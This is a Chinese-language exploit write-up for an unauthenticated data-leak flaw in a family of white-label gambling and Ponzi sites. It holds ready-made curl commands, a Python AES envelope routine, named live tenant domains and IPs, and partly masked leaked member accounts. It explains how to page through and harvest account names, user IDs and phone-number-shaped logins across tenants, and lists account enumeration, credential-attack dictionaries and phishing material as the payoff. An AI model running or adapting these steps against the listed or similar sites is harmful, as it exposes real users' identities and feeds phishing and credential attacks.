# WG-lobby 系白标资金盘：公告广场 publicityPlaza 匿名读取第三方会员资料

产品族：WG-lobby 系白标资金盘 / 白标赌场（/hall/api 网关，siteCode 白标，rolldown/Vite SPA，AES-CBC 信封）。
缺陷：message 模块的「公告广场」社区读接口完全没有鉴权，只校验站点头 + 一个公开 staticToken。

## 前置条件

- /hall 前缀可达（源站 IP 直连，或解析到同一 IP 的落地域名均可）
- 本机有系统代理时必须绕过：`curl --noproxy '*'` / `requests(trust_env=False)`。走代理会拿到代理页，出现「200 但内容是 HTML」的假阳性。
- 已知该租户的 siteCode 与其启用的 currency（资金盘常见 USDT / CNY）。
- 一个公开 staticToken：由匿名 `getSysInfo` 返回，平台级共享、前端 bundle 里也能取到，**不是用户凭据**，无须登录。
- 不需要：账号、Cookie、Authorization、device、x-object-id、session_key。

## 0) 取 staticToken

```bash
curl -sS -k --noproxy '*' --http1.1 \
  'https://<HOST>/hall/api/gohal/getSysInfo?os_type=4' \
  -H 'siteCode: <SITE_CODE>' -H 'currency: <CURRENCY>'
# 取响应 data.token 作为后续 token 头
```

## 1) 首页广场（拿到 publisher 完整资料）

```bash
curl -sS -k --noproxy '*' --http1.1 \
  -X POST 'https://<HOST>/hall/api/message/publicityPlaza/homePage' \
  -H 'siteCode: <SITE_CODE>' -H 'currency: <CURRENCY>' \
  -H 'x-version: 9' -H 'token: <STATIC_TOKEN>' \
  -H 'Content-Type: text/plain' \
  --data '{}'
```

判据回显形态（实测约 60KB）：

```json
{"code":1,"data":{"publisher":{"id":5790053,"account":"guest_58839658","nickname":"<昵称>","avatar":"...","bio":"..."},"...":"..."}}
```

`publisher.account / nickname / avatar / bio` 均为第三方发布者，未打码。

## 2) 关键词搜索（批量回他人帖子 + 图片 URL）

```bash
curl -sS -k --noproxy '*' --http1.1 \
  -X POST 'https://<HOST>/hall/api/message/publicityPlaza/search' \
  -H 'siteCode: <SITE_CODE>' -H 'currency: <CURRENCY>' \
  -H 'x-version: 9' -H 'token: <STATIC_TOKEN>' \
  -H 'Content-Type: text/plain' \
  --data '{"keyword":"6"}'
```

判据（实测约 76KB）：

```json
{"code":1,"data":[{"id":6000167,"content":"<帖子正文>",
  "imgUrl":"{$WG_BUCKET_SITE$}/publicityplaza/upload/<useridx>_<yyyymmddHHMMSS.mmm>.jpg",
  "useridx":..., "account":"...", "nickname":"..."}, ...]}
```

注意图片文件名里直接内嵌 useridx，即便正文列表被前端打码，附件 URL 仍可反推账号。

## 3) 分页枚举全部帖子

```bash
curl -sS -k --noproxy '*' --http1.1 \
  -X POST 'https://<HOST>/hall/api/message/publicityPlaza/all' \
  -H 'siteCode: <SITE_CODE>' -H 'currency: <CURRENCY>' \
  -H 'x-version: 9' -H 'token: <STATIC_TOKEN>' \
  -H 'Content-Type: text/plain' \
  --data '{"page":1,"size":30}'
```

翻页递增 `page` 即可持续收割 account / useridx / nickname / 帖子正文 / 图片 URL。

## 4) 变体：K1 信封通道（部分租户要求 x-data-mode: chipher）

在租户 1859（asd.755ok22.com）、1587（asd.4213vip5.com）上，明文体未作为基线测试，实测走的是
「公开 staticToken 派生 K1 → AES-128-CBC 加密请求体、加密响应体」通道：

```python
import hashlib, base64, json
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

def k1_of(tok):
    return hashlib.md5((tok + hashlib.md5(tok.encode()).hexdigest()).encode()).hexdigest()[2:18]

K1 = k1_of(STATIC_TOKEN)          # 例：46233ef7d5e864a0
IV = b"5421698523412578"
aes = AES.new(K1.encode(), AES.MODE_CBC, IV)
body = base64.b64encode(aes.encrypt(pad(json.dumps({"page":1,"pageSize":50}).encode(), 16))).decode()

# POST /hall/api/message/publicityPlaza/all
# 头：siteCode, currency, token=<STATIC_TOKEN>, x-version: 9,
#     x-data-mode: chipher, Content-Type: text/plain
## 响应体同样 AES-128-CBC(K1, IV) → base64，解密后取 JSON；未加密时直接按明文解析
```

实测回显（脱敏）：

```text
POST https://<租户1859落地域>/hall/api/message/publicityPlaza/all
头 siteCode:1859 currency:CNY x-version:9 x-data-mode:chipher token:<公开 staticToken>
→ HTTP 200 / 63340B；解密 {"code":1,"msg":"返回成功","data":{"list":[
    {"account":"lmy****","nickname":"喵呜","useridx":100756243,...}, ... ]}}
   data 50302B；另有 account=xcgx**** / bpbz****

POST https://<租户1587落地域>/hall/api/message/publicityPlaza/all
头 siteCode:1587 currency:CNY ... 
→ HTTP 200 / 63852B；data 50768B；account=pwyb**** / uokr**** / 182****9747（手机号形态）
1859 侧另见手机号形态 account=132****6965

对照（同路由，siteCode:2186）→ HTTP 200 / 108B / code=1 / data=[]（该户广场无真实玩家）
```

判据：**同一手法在无内容租户上返回空列表、在有内容租户上返回真实第三方 account**，
可排除「统一空壳/边缘拦截层伪造」的假阳性。

## 判据汇总

1. HTTP 200 且响应 JSON（或解密后）`code=1`；
2. `data` 中出现**某条记录并不属于本请求账号**（本请求本身就无账号）的 `account` / `useridx` / `nickname`；
3. 可翻页，越大 page 仍持续返回他人记录；`imgUrl` 命中 `/publicityplaza/upload/\d+_\d{8,}\.\d+\.(jpg|png|...)`。

三条同时成立才是「未授权读取他人资料」，只返回空列表或自家游客信息则未命中。

## 跨租户复现记录（同一路由，同一公开 staticToken）

| 租户 siteCode | 入口 | 通道 | 结果 |
|---|---|---|---|
| 101 | 源站 153.43.199.140 | 明文体 | 200 / 60KB / code=1，publisher.account 未打码 |
| 3316 | 源站 153.43.178.161 | 明文体 | 200 / 52KB / code=1，publisher.account 未打码 |
| 1859 | asd.755ok22.com | K1 信封 | 200 / 63340B，data 50302B，含真实会员 account/nickname/useridx |
| 1587 | asd.4213vip5.com | K1 信封 | 200 / 63852B，data 50768B，含手机号形态 account |
| 2186 | api-2186.<域> | 明文体 | 200 / 108B / data=[]（该户无真实玩家，作对照） |

要点：staticToken 平台级共享，**换租户只需换 siteCode/currency 头，token 不变**，可横向枚举整族白标盘的账号清单。

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 200 但返回 HTML / 代理页 | 走了系统代理，需 `--noproxy '*'` 或 `trust_env=False` |
| 415 / 空体 / code 异常 | 缺 `Content-Type: text/plain` 或 `x-version: 9` |
| 请求体发出去但 code 异常、响应无法解析 | 该租户要密文通道：加 `x-data-mode: chipher` + K1 信封（见第 4 节） |
| 410099 / 数据为空 | currency 不是该租户启用的币种；或 siteCode 与落地域不匹配 |
| 只有本租户少量内容 | 打到了另一套独立广场用户空间，属正常（见边界） |

## 边界（重要，避免误判后续链路）

- 广场 / WG lobby 的 `useridx` 属**独立用户空间**：在多个租户（实测 9 个）的 `memberInfo` 里都查不到，**跨空间不通用**。
- 1859/1587 泄露的 `account` 是会员充值/登录账号名（含手机号形态），价值在**账号枚举、凭据攻击字典、客户标识清单**；样本中未见姓名/邮箱/银行卡/提现账户。
- 因此本漏洞的产出是「第三方会员账号标识 + 社交画像」，不能直接拿 useridx 当会员 ID 去撞会员 PII、资金、提现类接口。
- 影响面：批量账号枚举、社工与钓鱼素材、画像关联；不含可直接造成资金损失的写操作。